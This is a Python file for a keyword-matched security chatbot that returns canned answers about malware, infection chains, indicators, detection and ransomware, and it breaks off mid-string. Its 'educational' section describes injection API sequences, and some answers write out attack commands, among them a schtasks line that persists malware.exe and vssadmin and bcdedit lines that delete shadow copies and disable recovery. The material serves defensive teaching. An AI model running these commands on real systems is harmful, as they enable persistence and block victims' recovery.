"""
Cybersecurity Knowledge Base
Contains all expert knowledge for threat analysis and security guidance
"""

import random
import re

class KnowledgeBase:
    """Complete cybersecurity knowledge repository"""
    
    @staticmethod
    def get_response(query: str) -> str:
        """
        Get intelligent response based on query
        
        Args:
            query: User's security-related question
            
        Returns:
            Detailed response (always returns a string, never None)
        """
        query_lower = query.lower().strip()
        
        # === BASIC IDENTITY QUESTIONS ===
        if any(phrase in query_lower for phrase in ['who are you', 'what are you', 'introduce yourself', 'tell me about yourself', 'aap kon', 'kon ho', 'tum kon', 'apna naam', 'your name', 'what is your name']):
            return """🤖 **I am Cyber AI - Your Defensive Cybersecurity Intelligence Assistant**

I'm an AI-powered **DEFENSIVE** security expert. I do NOT hack attackers - instead, I protect systems ethically and legally.

**🛡️ My Core Defensive Capabilities:**
- **Threat Intelligence** - Collect and analyze threat data from global sources
- **Log Analysis** - Detect IPs, domains, patterns in logs
- **Evidence Collection** - Gather forensic evidence for investigation
- **Attack Blocking** - Block malicious traffic and threats
- **System Protection** - Keep systems safe and secure

**⚠️ IMPORTANT - I am DEFENSIVE, NOT Offensive:**
- ❌ I do NOT hack back attackers
- ❌ I do NOT launch attacks
- ❌ I do NOT exploit vulnerabilities offensively
- ✅ I DETECT threats and attackers
- ✅ I BLOCK malicious activity
- ✅ I COLLECT evidence for authorities
- ✅ I PROTECT and DEFEND systems

**💡 What I Can Help With:**
• Threat Intelligence - IOCs, TTPs, threat feeds
• Log Analysis - SIEM, patterns, anomalies
• Evidence Collection - Forensics, chain of custody
• Attack Blocking - Firewall rules, WAF, IDS/IPS
• System Hardening - Security configurations

**Ask me anything about cybersecurity!** 🔒"""

        # === WHAT IS CYBER SECURITY ===
        if any(phrase in query_lower for phrase in ['what is cybersecurity', 'what is cyber security', 'define cybersecurity', 'cybersecurity kya hai', 'cyber security kya']):
            return """🔐 **What is Cybersecurity?**

**Cybersecurity** is the practice of protecting computers, networks, programs, and data from unauthorized access, attacks, damage, or theft.

**🎯 Key Areas of Cybersecurity:**

1. **Network Security** - Protecting network infrastructure from attacks
2. **Application Security** - Securing software and applications
3. **Information Security** - Protecting data confidentiality & integrity
4. **Cloud Security** - Securing cloud-based systems and data
5. **Endpoint Security** - Protecting devices (laptops, phones, servers)
6. **Identity & Access Management** - Controlling who can access what

**⚠️ Why is Cybersecurity Important?**
- Protects sensitive data (personal, financial, business)
- Prevents financial losses from cyber attacks
- Maintains business reputation and customer trust
- Ensures compliance with regulations (GDPR, HIPAA)
- Protects critical infrastructure (hospitals, power grids)

**🔒 Cybersecurity = Protection + Detection + Response**"""

        # === BASIC SECURITY TIPS ===
        if any(phrase in query_lower for phrase in ['security tips', 'basic security', 'how to stay safe', 'protect myself', 'safe online', 'online safety']):
            return """🛡️ **Top 10 Essential Cybersecurity Tips**

**1. Strong Passwords** 🔑
   - Use 12+ characters with mix of letters, numbers, symbols
   - Never reuse passwords across accounts
   - Use a password manager (Bitwarden, 1Password)

**2. Enable Two-Factor Authentication (2FA)** 📱
   - Add extra layer of security to all accounts
   - Use authenticator apps over SMS when possible

**3. Keep Software Updated** 🔄
   - Enable automatic updates on all devices
   - Update operating systems, browsers, and apps

**4. Be Careful with Emails** 📧
   - Don't click suspicious links or attachments
   - Verify sender before responding to requests
   - Look for phishing red flags (urgency, grammar errors)

**5. Use Antivirus/Anti-malware** 🦠
   - Install reputable security software
   - Run regular scans

**6. Secure Your Wi-Fi** 📶
   - Use WPA3/WPA2 encryption
   - Change default router passwords
   - Avoid public Wi-Fi for sensitive activities

**7. Backup Your Data** 💾
   - Regular backups to external drive and cloud
   - Test your backups periodically

**8. Be Careful What You Share** 🌐
   - Limit personal info on social media
   - Don't overshare online

**9. Use HTTPS** 🔒
   - Look for padlock icon in browser
   - Don't enter sensitive data on HTTP sites

**10. Think Before You Click** 🤔
   - If something seems too good to be true, it probably is
   - Verify unknown requests through other channels"""

        # === TYPES OF CYBER ATTACKS ===
        if any(phrase in query_lower for phrase in ['types of attacks', 'types of cyber attacks', 'attack types', 'common attacks', 'cyber attack types', 'list attacks']):
            return """⚔️ **Common Types of Cyber Attacks**

**1. Phishing** 🎣
   - Fake emails/websites to steal credentials
   - Most common attack vector

**2. Malware** 🦠
   - Viruses, Worms, Trojans, Spyware
   - Malicious software that damages systems

**3. Ransomware** 💰
   - Encrypts your files, demands payment
   - Can cripple organizations

**4. DDoS (Distributed Denial of Service)** 🌊
   - Floods servers with traffic
   - Makes websites/services unavailable

**5. SQL Injection** 💉
   - Attacks databases through web forms
   - Steals or manipulates data

**6. Cross-Site Scripting (XSS)** ⚡
   - Injects malicious scripts into websites
   - Steals user sessions/data

**7. Man-in-the-Middle (MitM)** 👤
   - Intercepts communication between parties
   - Eavesdrops or alters messages

**8. Password Attacks** 🔐
   - Brute force, dictionary attacks
   - Credential stuffing

**9. Social Engineering** 🎭
   - Manipulating people to reveal info
   - Pretexting, baiting, tailgating

**10. Zero-Day Exploits** 🎯
   - Attacks using unknown vulnerabilities
   - No patch available yet

**Each attack type requires specific defenses!**"""

        # === HACKING QUESTIONS ===
        if any(phrase in query_lower for phrase in ['what is hacking', 'hacking kya hai', 'types of hackers', 'who is hacker', 'hacker types']):
            return """💻 **Understanding Hacking & Hackers**

**What is Hacking?**
Hacking is the practice of modifying or exploiting computer systems and networks, often to find security weaknesses.

**🎭 Types of Hackers:**

**1. White Hat (Ethical Hackers)** 👼
   - Legal, authorized security testing
   - Help organizations find vulnerabilities
   - Work as security consultants/penetration testers

**2. Black Hat (Malicious Hackers)** 😈
   - Illegal, unauthorized access
   - Steal data, money, or cause damage
   - Cybercriminals

**3. Grey Hat** ⚖️
   - Mix of ethical and unethical
   - May find vulnerabilities without permission
   - But don't have malicious intent

**4. Script Kiddies** 👶
   - Use existing tools without understanding
   - Less skilled, but can still cause damage

**5. Hacktivists** 🎭
   - Hacking for political/social causes
   - Example: Anonymous group

**6. Nation-State Hackers** 🏛️
   - Government-sponsored
   - Espionage, cyber warfare
   - Most sophisticated attacks

**⚠️ Ethical Hacking is Legal & Important!**
- Only hack systems you own or have permission to test
- Report vulnerabilities responsibly
- Certifications: CEH, OSCP, CompTIA PenTest+"""

        # =====================================================
        # MALWARE COMPLETE KNOWLEDGE
        # =====================================================
        
        # === MALWARE OVERVIEW ===
        if any(phrase in query_lower for phrase in ['what is malware', 'malware kya hai', 'malware types', 'type of malware', 'malware explain', 'about malware']):
            return """🦠 **Malware - Complete Understanding**

**What is Malware?**
Malware (Malicious Software) is any software intentionally designed to cause damage, steal data, or gain unauthorized access to computer systems.

---

**🎯 TYPES OF MALWARE:**

**1. Virus** 🔴
```
Definition: Self-replicating code that attaches to programs
Spread: Requires user action (running infected file)
Damage: Corrupts files, slows system, spreads
Example: ILOVEYOU, Melissa
```

**2. Worm** 🐛
```
Definition: Self-replicating, spreads without user action
Spread: Network vulnerabilities, email, shares
Damage: Network congestion, backdoors
Example: WannaCry, Conficker, Slammer
```

**3. Trojan Horse** 🐴
```
Definition: Disguised as legitimate software
Spread: Downloads, email attachments, fake software
Damage: Backdoor access, data theft
Example: Zeus, Emotet, DarkComet
```

**4. Ransomware** 💰
```
Definition: Encrypts files, demands ransom
Spread: Phishing, RDP, vulnerabilities
Damage: Data encryption, business disruption
Example: WannaCry, REvil, LockBit, Conti
```

**5. Spyware** 👁️
```
Definition: Secretly monitors user activity
Spread: Bundled software, exploits
Damage: Privacy violation, credential theft
Example: Pegasus, FinFisher, CoolWebSearch
```

**6. Rootkit** 🔓
```
Definition: Hides deep in OS, provides persistent access
Spread: Exploits, infected software
Damage: Complete system control, undetectable
Example: Necurs, ZeroAccess, TDSS
```

**7. Keylogger** ⌨️
```
Definition: Records keystrokes
Spread: Trojans, physical access
Damage: Password theft, credential harvesting
Example: Olympic Vision, HawkEye
```

**8. Adware** 📢
```
Definition: Displays unwanted advertisements
Spread: Free software bundles
Damage: Annoyance, privacy issues
Example: Fireball, DollarRevenue
```

**9. Botnet** 🤖
```
Definition: Network of infected computers
Spread: Various malware types
Damage: DDoS attacks, spam, mining
Example: Mirai, Emotet, TrickBot
```

**10. Fileless Malware** 👻
```
Definition: Runs in memory, no files on disk
Spread: Exploits, malicious scripts
Damage: Hard to detect, persistent
Example: PowerShell attacks, Cobalt Strike
```

---

**📊 MALWARE BY PURPOSE:**

| Purpose | Malware Types |
|---------|---------------|
| **Financial Gain** | Ransomware, Banking Trojans |
| **Data Theft** | Spyware, Keyloggers, RATs |
| **Espionage** | APT malware, Rootkits |
| **Disruption** | Wipers, DDoS bots |
| **Cryptomining** | Cryptojackers |

**🦠 Know Your Enemy → Defend Better!**"""

        # === HOW MALWARE WORKS ===
        if any(phrase in query_lower for phrase in ['how malware works', 'malware kaam', 'malware mechanism', 'malware working', 'malware function']):
            return """⚙️ **How Malware Works - Internal Mechanics**

**Understanding malware internals helps in detection and defense.**

---

**🔄 MALWARE LIFECYCLE:**

```
1. DELIVERY → How it reaches target
    ↓
2. EXECUTION → How it runs on system
    ↓
3. PERSISTENCE → How it survives reboot
    ↓
4. COMMAND & CONTROL → How it communicates
    ↓
5. ACTION → What damage it does
    ↓
6. EXFILTRATION → How it steals data
```

---

**📦 DELIVERY MECHANISMS:**

**1. Email Attachments:**
```
- Malicious Office documents (macros)
- PDF with embedded JavaScript
- Executable disguised as document
- Archive files (ZIP, RAR) with malware
```

**2. Drive-by Downloads:**
```
- Exploit kits on compromised websites
- Malicious advertisements (malvertising)
- Watering hole attacks
- Browser vulnerabilities
```

**3. Social Engineering:**
```
- Fake software updates
- Cracked software/keygens
- Fake antivirus alerts
- USB drop attacks
```

**4. Network Attacks:**
```
- Exploiting vulnerabilities (EternalBlue)
- Brute force RDP
- SMB/Network share spreading
- Supply chain attacks
```

---

**⚡ EXECUTION TECHNIQUES:**

**1. Direct Execution:**
```
User runs → malware.exe
- Double-clicking downloaded file
- Opening email attachment
```

**2. Script-Based:**
```
PowerShell: powershell -enc [Base64]
VBScript: wscript malware.vbs
JavaScript: cscript malware.js
```

**3. Document Macros:**
```
Office macro → Downloads & runs payload
- Auto_Open, Document_Open
- WMI, PowerShell spawning
```

**4. Exploits:**
```
Vulnerability → Code execution
- Buffer overflow
- Use-after-free
- Remote code execution (RCE)
```

**5. DLL Injection:**
```
Inject malicious DLL → Running process
- DLL Side-loading
- Process hollowing
- Reflective DLL injection
```

---

**🔧 MALWARE COMPONENTS:**

```
┌─────────────────────────────────────────┐
│           MALWARE ARCHITECTURE          │
├─────────────────────────────────────────┤
│  PACKER/CRYPTER                         │
│  └── Obfuscates malware from AV         │
├─────────────────────────────────────────┤
│  LOADER/DROPPER                         │
│  └── Downloads/extracts main payload    │
├─────────────────────────────────────────┤
│  MAIN PAYLOAD                           │
│  ├── Core malicious functionality       │
│  ├── Persistence mechanisms             │
│  └── C2 communication                   │
├─────────────────────────────────────────┤
│  MODULES (Optional)                     │
│  ├── Keylogger                          │
│  ├── Screen capture                     │
│  ├── File stealer                       │
│  └── Lateral movement                   │
└─────────────────────────────────────────┘
```

**⚙️ Understand Mechanics → Build Better Defense!**"""

        # === HOW MALWARE INFECTS SYSTEM ===
        if any(phrase in query_lower for phrase in ['malware infect', 'system infect', 'how virus spread', 'infection method', 'malware spread', 'how malware enter']):
            return """🎯 **How Malware Infects Systems - Infection Chain**

**Understanding infection chain helps prevent and detect attacks.**

---

**📧 INFECTION VECTOR 1: EMAIL**

```
PHISHING EMAIL ATTACK CHAIN:
━━━━━━━━━━━━━━━━━━━━━━━━━━━
1. Attacker sends phishing email
   └── "Invoice_2024.docx" attachment
   
2. User opens document
   └── "Enable Macros" prompt appears
   
3. User enables macros
   └── Macro executes PowerShell
   
4. PowerShell downloads payload
   └── C:/Users/victim/AppData/Local/Temp/payload.exe
   
5. Payload executes
   └── Establishes persistence
   └── Connects to C2 server
```

**🌐 INFECTION VECTOR 2: WEB EXPLOIT**

```
DRIVE-BY DOWNLOAD ATTACK:
━━━━━━━━━━━━━━━━━━━━━━━━
1. User visits compromised website
   
2. Exploit kit probes browser
   └── Checks browser, plugins, OS version
   
3. Exploit triggers vulnerability
   └── Flash, Java, Browser exploit
   
4. Shellcode executes
   └── Downloads malware to temp folder
   
5. Malware runs silently
   └── No user interaction needed
```

**💾 INFECTION VECTOR 3: USB/REMOVABLE MEDIA**

```
USB DROP ATTACK:
━━━━━━━━━━━━━━━
1. Attacker leaves USB in parking lot
   
2. Curious employee plugs in USB
   
3. AutoRun executes (older systems)
   OR User opens "Employee_Salaries.pdf.exe"
   
4. Malware installs
   └── May spread to network shares
```

**🔓 INFECTION VECTOR 4: NETWORK EXPLOITATION**

```
WORM SPREADING (e.g., WannaCry):
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
1. Initial infection (any method)

2. Worm scans network
   └── Port 445 (SMB) open?
   
3. Exploits EternalBlue vulnerability
   └── Remote code execution
   
4. Payload drops on target
   └── Repeats process on new machine
   
5. Spreads exponentially
   └── Entire network infected in minutes
```

---

**🔐 SYSTEM COMPROMISE STEPS:**

```
STEP 1: INITIAL ACCESS
├── User runs malware
├── Exploit executes code
└── Macro/Script runs

STEP 2: SYSTEM RECONNAISSANCE
├── whoami /all
├── ipconfig /all
├── net user, net group
└── systeminfo

STEP 3: PRIVILEGE ESCALATION
├── Exploit local vulnerabilities
├── Token manipulation
├── UAC bypass
└── Credential harvesting

STEP 4: PERSISTENCE
├── Registry run keys
├── Scheduled tasks
├── Services
├── Startup folder
└── WMI subscriptions

STEP 5: LATERAL MOVEMENT
├── Pass-the-hash
├── PsExec
├── WMI/WinRM
└── RDP

STEP 6: DATA EXFILTRATION
├── Compress & encrypt
├── Upload to C2
├── DNS tunneling
└── Cloud storage
```

**🎯 Know the Chain → Break the Chain!**"""

        # === MALWARE INDICATORS (IOCs) ===
        if any(phrase in query_lower for phrase in ['malware indicator', 'malware ioc', 'malware sign', 'malware symptom', 'infection sign', 'malware traces', 'malware evidence']):
            return """🔍 **Malware Indicators of Compromise (IOCs)**

**What traces does malware leave behind?**

---

**📁 FILE SYSTEM INDICATORS:**

**Suspicious File Locations:**
```
Windows:
├── C:/Users/*/AppData/Local/Temp/
├── C:/Users/*/AppData/Roaming/
├── C:/Windows/Temp/
├── C:/ProgramData/
├── C:/Windows/System32/ (unusual files)
└── Hidden folders anywhere

Linux:
├── /tmp/
├── /var/tmp/
├── /dev/shm/
├── Hidden files (.*) in home dirs
└── Unusual /usr/bin or /bin files
```

**Suspicious File Names:**
```
├── Random names: svchost32.exe, svch0st.exe
├── Double extensions: invoice.pdf.exe
├── Spaces before extension: file .exe
├── Unicode tricks: file.exe (with hidden chars)
└── Legitimate names in wrong location
```

**Suspicious File Hashes:**
```
Check on VirusTotal:
MD5: d41d8cd98f00b204e9800998ecf8427e
SHA1: da39a3ee5e6b4b0d3255bfef95601890afd80709
SHA256: e3b0c44298fc1c149afbf4c8996fb...
```

---

**📝 REGISTRY INDICATORS (Windows):**

**Persistence Keys:**
```
HKCU/Software/Microsoft/Windows/CurrentVersion/Run
HKLM/Software/Microsoft/Windows/CurrentVersion/Run
HKCU/Software/Microsoft/Windows/CurrentVersion/RunOnce
HKLM/SYSTEM/CurrentControlSet/Services
HKLM/Software/Microsoft/Windows NT/CurrentVersion/Winlogon
```

**Signs to Look For:**
```
├── Unknown executables in Run keys
├── Base64 encoded commands
├── PowerShell execution
├── Unusual service entries
└── Modified Winlogon Shell/Userinit
```

---

**🖥️ PROCESS INDICATORS:**

**Suspicious Process Behaviors:**
```
├── svchost.exe NOT running from System32
├── Multiple instances of single-instance processes
├── Processes with misspelled names
├── Unusual parent-child relationships
├── cmd.exe spawned by Office applications
├── PowerShell spawned by wscript.exe
├── High CPU/Memory by unknown process
└── Processes making many network connections
```

**Suspicious Parent-Child:**
```
NORMAL: explorer.exe → notepad.exe
SUSPICIOUS: 
├── WINWORD.EXE → cmd.exe → powershell.exe
├── outlook.exe → mshta.exe
└── excel.exe → wmic.exe
```

---

**🌐 NETWORK INDICATORS:**

**Suspicious Network Activity:**
```
├── Connections to known bad IPs/domains
├── Unusual outbound ports (4444, 5555, etc.)
├── DNS queries to random-looking domains
├── Beaconing patterns (regular intervals)
├── Large data uploads (especially at night)
├── Encrypted traffic to unusual destinations
├── DNS over HTTPS to non-standard servers
└── TOR network connections
```

**C2 Indicators:**
```
├── Regular HTTP/HTTPS beacons
├── Base64 in URLs or cookies
├── User-Agent anomalies
├── Long DNS queries (tunneling)
└── Traffic to newly registered domains
```

---

**📊 BEHAVIORAL INDICATORS:**

**System Behavior Changes:**
```
├── Slow system performance
├── Disabled antivirus/Windows Defender
├── Disabled Windows Update
├── Modified hosts file
├── New admin accounts created
├── Changed firewall rules
├── Unexpected reboots
├── Files encrypted with strange extensions
└── Ransom notes appearing
```

---

**🛠️ IOC DETECTION TOOLS:**

| Tool | Purpose |
|------|---------|
| **Autoruns** | Persistence locations |
| **Process Explorer** | Running processes |
| **TCPView** | Network connections |
| **YARA** | Pattern matching |
| **Volatility** | Memory analysis |
| **Sysmon** | Enhanced logging |

**🔍 Find IOCs → Confirm Infection → Remediate!**"""

        # === MALWARE DETECTION ===
        if any(phrase in query_lower for phrase in ['detect malware', 'malware detect', 'find malware', 'scan malware', 'malware analysis', 'identify malware']):
            return """🔎 **Malware Detection - How to Find Malware**

**Multiple detection methods for comprehensive coverage.**

---

**🛡️ DETECTION METHODS:**

**1. Signature-Based Detection:**
```
How it works:
├── Database of known malware signatures
├── File hash matching
├── Pattern matching in file content
├── Fast but only detects known malware

Tools: Antivirus, YARA rules
Limitation: Zero-day malware bypasses
```

**2. Heuristic/Behavioral Detection:**
```
How it works:
├── Analyzes behavior, not signatures
├── Looks for suspicious actions:
│   ├── Disabling security software
│   ├── Modifying system files
│   ├── Keylogging behavior
│   └── Network beaconing
├── Can detect new/unknown malware

Tools: EDR, Sandboxes
Limitation: False positives possible
```

**3. Sandboxing:**
```
How it works:
├── Execute file in isolated environment
├── Monitor all actions:
│   ├── File operations
│   ├── Registry changes
│   ├── Network connections
│   └── Process creation
├── Analyze behavior report

Tools: Any.Run, Cuckoo, Joe Sandbox
Limitation: Sandbox-aware malware evades
```

**4. Memory Analysis:**
```
How it works:
├── Capture RAM dump
├── Analyze running processes
├── Find injected code
├── Detect fileless malware

Tools: Volatility, MemProcFS
Use: Post-incident analysis
```

---

**🔍 MANUAL DETECTION STEPS:**

**Step 1: Check Running Processes**
```powershell
# Windows
Get-Process | Sort-Object CPU -Descending
tasklist /v

# Look for:
# - Unknown process names
# - High CPU usage
# - Suspicious parent processes
```

**Step 2: Check Network Connections**
```powershell
# Windows
netstat -ano | findstr ESTABLISHED
Get-NetTCPConnection -State Established

# Look for:
# - Unknown destination IPs
# - Unusual ports
# - Processes with many connections
```

**Step 3: Check Autoruns/Persistence**
```powershell
# Use Sysinternals Autoruns
# Or check manually:
reg query HKCU/Software/Microsoft/Windows/CurrentVersion/Run
reg query HKLM/Software/Microsoft/Windows/CurrentVersion/Run
schtasks /query /fo LIST /v
```

**Step 4: Check Recent Files**
```powershell
# Recently created executables
Get-ChildItem -Path C:/Users -Recurse -Include *.exe,*.dll,*.ps1 | 
  Where-Object {$_.CreationTime -gt (Get-Date).AddDays(-7)}
```

**Step 5: Check Event Logs**
```powershell
# Security events
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4688} -MaxEvents 50

# PowerShell logs
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational'; ID=4104}
```

---

**🧪 MALWARE ANALYSIS TYPES:**

**Static Analysis (Without Running):**
```
├── File hash calculation
├── String extraction (strings.exe)
├── PE header analysis
├── Import/Export table review
├── Packer detection
├── YARA rule matching
```

**Dynamic Analysis (Running in Sandbox):**
```
├── Process monitoring
├── File system changes
├── Registry modifications
├── Network traffic capture
├── API call logging
├── Memory analysis
```

---

**🛠️ DETECTION TOOLS:**

| Tool | Type | Purpose |
|------|------|---------|
| **VirusTotal** | Online | Multi-AV scan |
| **Hybrid Analysis** | Online | Sandbox analysis |
| **Any.Run** | Online | Interactive sandbox |
| **PEStudio** | Static | PE analysis |
| **IDA Pro** | Static | Disassembly |
| **x64dbg** | Dynamic | Debugging |
| **Procmon** | Dynamic | Process monitoring |
| **Wireshark** | Network | Traffic analysis |

**🔎 Detect → Analyze → Understand → Defend!**"""

        # === MALWARE PREVENTION/STOPPING ===
        if any(phrase in query_lower for phrase in ['stop malware', 'prevent malware', 'malware prevention', 'remove malware', 'block malware', 'malware defense', 'protect from malware']):
            return """🛡️ **Malware Prevention & Stopping**

**Multi-layered defense against malware.**

---

**🔒 PREVENTION LAYERS:**

**Layer 1: Email Security**
```
├── Email filtering/gateway
├── Attachment sandboxing
├── Link scanning
├── SPF/DKIM/DMARC
├── User awareness training
└── Block macro-enabled docs from external
```

**Layer 2: Web Security**
```
├── Web proxy/filtering
├── DNS filtering
├── Browser isolation
├── Disable unnecessary plugins
├── Block known bad categories
└── SSL inspection
```

**Layer 3: Endpoint Protection**
```
├── Next-gen antivirus (NGAV)
├── EDR solution
├── Application whitelisting
├── Host-based firewall
├── Device control (USB blocking)
└── Exploit prevention
```

**Layer 4: Network Security**
```
├── Network segmentation
├── IDS/IPS
├── Network monitoring
├── Egress filtering
├── Block known C2 infrastructure
└── DNS sinkholing
```

---

**⚡ IMMEDIATE RESPONSE ACTIONS:**

**If Malware Detected:**
```
1. ISOLATE IMMEDIATELY
   └── Disconnect from network (don't power off)
   
2. PRESERVE EVIDENCE
   └── Take memory dump before anything
   
3. IDENTIFY SCOPE
   └── Which systems are affected?
   
4. CONTAIN SPREAD
   └── Block malware hashes, IPs, domains
   
5. ERADICATE
   └── Remove malware from all systems
   
6. RECOVER
   └── Restore from clean backups
   
7. LESSONS LEARNED
   └── How did it get in? Prevent recurrence
```

---

**🔧 STOPPING MALWARE - COMMANDS:**

**Block Malicious IP (Firewall):**
```powershell
# Windows
New-NetFirewallRule -DisplayName "Block Malware C2" -Direction Outbound -RemoteAddress 1.2.3.4 -Action Block

# Linux
iptables -A OUTPUT -d 1.2.3.4 -j DROP
```

**Block Malicious Domain (Hosts):**
```
# Add to C:/Windows/System32/drivers/etc/hosts
0.0.0.0 malicious-domain.com
0.0.0.0 c2-server.evil
```

**Kill Malicious Process:**
```powershell
# Windows
Stop-Process -Name "malware" -Force
taskkill /F /IM malware.exe
wmic process where name="malware.exe" delete

# Linux
kill -9 $(pgrep malware)
pkill -9 malware
```

**Remove Persistence:**
```powershell
# Remove from Registry Run key
Remove-ItemProperty -Path "HKCU:/Software/Microsoft/Windows/CurrentVersion/Run" -Name "MalwareName"

# Remove scheduled task
Unregister-ScheduledTask -TaskName "MalwareTask" -Confirm:$false

# Remove service
sc delete MalwareService
```

**Quarantine File:**
```powershell
# Move to quarantine
Move-Item "C:/malware.exe" "C:/Quarantine/malware.exe.quarantine"

# Set restrictive permissions
icacls "C:/Quarantine" /deny Everyone:(OI)(CI)X
```

---

**🛠️ PROTECTION TOOLS:**

| Category | Tools |
|----------|-------|
| **Antivirus** | Windows Defender, Malwarebytes, ESET |
| **EDR** | CrowdStrike, Carbon Black, SentinelOne |
| **Email Security** | Proofpoint, Mimecast, Microsoft Defender |
| **Web Security** | Zscaler, Cisco Umbrella, McAfee Web Gateway |
| **Network** | Snort, Suricata, Zeek |

---

**📋 PREVENTION CHECKLIST:**

```
☐ Antivirus/EDR installed and updated
☐ OS and software patched
☐ Email filtering enabled
☐ Web filtering active
☐ Backups tested and offline
☐ User training completed
☐ Application whitelisting configured
☐ Network segmented
☐ Least privilege enforced
☐ Incident response plan ready
```

**🛡️ Prevent → Detect → Respond → Recover!**"""

        # === RANSOMWARE SPECIFIC ===
        if any(phrase in query_lower for phrase in ['ransomware', 'ransom attack', 'file encrypt', 'ransomware attack', 'ransomware kya']):
            return """💰 **Ransomware - Complete Guide**

**What is Ransomware?**
Malware that encrypts your files and demands payment (ransom) for the decryption key.

---

**🎭 RANSOMWARE TYPES:**

**1. Crypto Ransomware:**
```
├── Encrypts files (documents, images, databases)
├── Demands Bitcoin/crypto payment
├── Provides decryption key after payment (maybe)
├── Examples: WannaCry, REvil, LockBit
```

**2. Locker Ransomware:**
```
├── Locks entire system/screen
├── Prevents access to computer
├── Files not encrypted, just inaccessible
├── Examples: WinLocker, Police Locker
```

**3. Double Extortion:**
```
├── Encrypts files AND
├── Steals data before encrypting
├── Threatens to leak data if not paid
├── Examples: Maze, REvil, Conti
```

**4. Triple Extortion:**
```
├── Encrypts + Steals data +
├── DDoS attacks or threatens customers
├── Maximum pressure tactics
```

---

**🔄 RANSOMWARE ATTACK CHAIN:**

```
1. INITIAL ACCESS
   ├── Phishing email
   ├── RDP brute force
   ├── VPN vulnerability
   └── Supply chain attack

2. RECONNAISSANCE
   ├── Network mapping
   ├── Find valuable data
   └── Identify backups

3. PRIVILEGE ESCALATION
   ├── Domain admin access
   └── Disable security tools

4. LATERAL MOVEMENT
   ├── Spread to all systems
   └── Access backup servers

5. DATA EXFILTRATION
   ├── Steal sensitive data
   └── Upload to attacker server

6. ENCRYPTION
   ├── Encrypt all files
   ├── Delete shadow copies
   └── Leave ransom note

7. EXTORTION
   ├── Demand payment
   ├── Threaten data leak
   └── Time pressure
```

---

**🔍 RANSOMWARE INDICATORS:**

```
FILE SYSTEM:
├── New extensions: .encrypted, .locked, .crypted
├── Ransom notes: README.txt, DECRYPT_INSTRUCTIONS.html
├── Modified file timestamps (mass changes)
├── Shadow copies deleted

PROCESS:
├── High disk activity (encryption)
├── vssadmin.exe delete shadows
├── wmic shadowcopy delete
├── bcdedit /set {default} recoveryenabled No

NETWORK:
├── C2 communication
├── Data upload before encryption
├── TOR connections
```

---

**🛡️ RANSOMWARE PREVENTION:**

```
1. BACKUP STRATEGY (3-2-1 Rule)
   ├── 3 copies of data
   ├── 2 different media
   └── 1 offsite/offline

2. PATCH MANAGEMENT
   ├── OS updates
   ├── Application patches
   └── VPN/RDP patches

3. EMAIL SECURITY
   ├── Phishing filters
   ├── Attachment sandboxing
   └── User training

4. ACCESS CONTROL
   ├── MFA everywhere
   ├── Least privilege
   └── Disable RDP or use jump servers

5. NETWORK SECURITY
   ├── Segment networks
   ├── Monitor for anomalies
   └── Block known ransomware infrastructure
```

---

**⚡ RANSOMWARE RESPONSE:**

```
DO:
├── Isolate affected systems immediately
├── Preserve evidence (don't wipe)
├── Report to authorities (FBI IC3, CISA)
├── Check for decryptor (NoMoreRansom.org)
├── Restore from offline backups

DON'T:
├── Pay ransom (no guarantee)
├── Negotiate without expert help
├── Power off (may lose memory evidence)
├── Trust attacker's promises
```

---

**🔧 RANSOMWARE RECOVERY:**

```
1. Identify ransomware variant (ID Ransomware)
2. Check for free decryptor
3. Restore from clean backups
4. Rebuild systems if needed
5. Reset all credentials
6. Implement better defenses
7. Conduct post-incident review
```

**💰 Don't Pay → Prepare → Prevent → Recover!**"""

        # === MALWARE CREATION/INJECTION KNOWLEDGE (Educational) ===
        if any(phrase in query_lower for phrase in ['malware create', 'make malware', 'build malware', 'malware code', 'write malware', 'malware injection', 'inject malware', 'code injection']):
            return """🧬 **Malware Techniques - Educational Understanding**

**⚠️ FOR DEFENSIVE UNDERSTANDING ONLY**
Understanding how malware is created helps defenders detect and prevent attacks.

---

**📚 MALWARE DEVELOPMENT CONCEPTS:**

**1. Dropper/Loader:**
```
Purpose: Download and execute main payload
Stages:
├── Initial execution (user runs)
├── Connect to C2 or embedded URL
├── Download encrypted payload
├── Decrypt and execute in memory
└── Cleanup traces
```

**2. Payload Types:**
```
├── Reverse Shell - Connects back to attacker
├── RAT (Remote Access Trojan) - Full control
├── Keylogger - Captures keystrokes
├── Stealer - Exfiltrates credentials
├── Ransomware - Encrypts files
└── Cryptominer - Mines cryptocurrency
```

---

**💉 CODE INJECTION TECHNIQUES:**

**1. DLL Injection:**
```
Purpose: Inject code into running process
Method:
├── OpenProcess() - Get handle to target
├── VirtualAllocEx() - Allocate memory
├── WriteProcessMemory() - Write DLL path
├── CreateRemoteThread() - Execute LoadLibrary
Result: Malicious DLL loaded in target process

Detection:
├── Monitor for OpenProcess + WriteProcessMemory
├── Check loaded DLLs in processes
└── Use Sysmon Event ID 8 (CreateRemoteThread)
```

**2. Process Hollowing:**
```
Purpose: Replace legitimate process with malware
Method:
├── Create process suspended
├── Unmap original code
├── Write malicious code
├── Resume execution
Result: Malware runs as legitimate process

Detection:
├── Memory vs disk image mismatch
├── Suspended process creation
└── Memory scanning
```

**3. Reflective DLL Injection:**
```
Purpose: Load DLL without touching disk
Method:
├── DLL contains its own loader
├── Mapped directly in memory
├── No LoadLibrary call
Result: No disk evidence, evades AV

Detection:
├── Memory scanning for PE headers
├── Unbacked memory regions
└── Hook detection
```

**4. Process Doppelganging:**
```
Purpose: Evade detection using NTFS transactions
Method:
├── Create NTFS transaction
├── Write malware to transacted file
├── Create process from transaction
├── Rollback transaction (no file on disk)
Result: Process from non-existent file

Detection:
├── Monitor NTFS transactions
├── Process without backing file
```

---

**🔒 PERSISTENCE MECHANISMS:**

**Registry:**
```
HKCU/Software/Microsoft/Windows/CurrentVersion/Run
HKLM/Software/Microsoft/Windows/CurrentVersion/Run
HKLM/SYSTEM/CurrentControlSet/Services
```

**Scheduled Tasks:**
```
schtasks /create /tn "Update" /tr "malware.exe" /sc onlogon
```

**Startup Folder:**
```
%APPDATA%/Microsoft/Windows/Start Menu/Programs/Startup
```

**WMI Subscriptions:**
```
Event consumers that execute on system events
Very stealthy, survives reboots
```

**DLL Search Order Hijacking:**
```
Place malicious DLL where legit app searches first
```

---

**🛡️ DEFENSIVE DETECTION:**

**For Each Technique, Monitor:**
```
Injection:
├── Sysmon Event 8 (CreateRemoteThread)
├── Sysmon Event 10 (ProcessAccess)
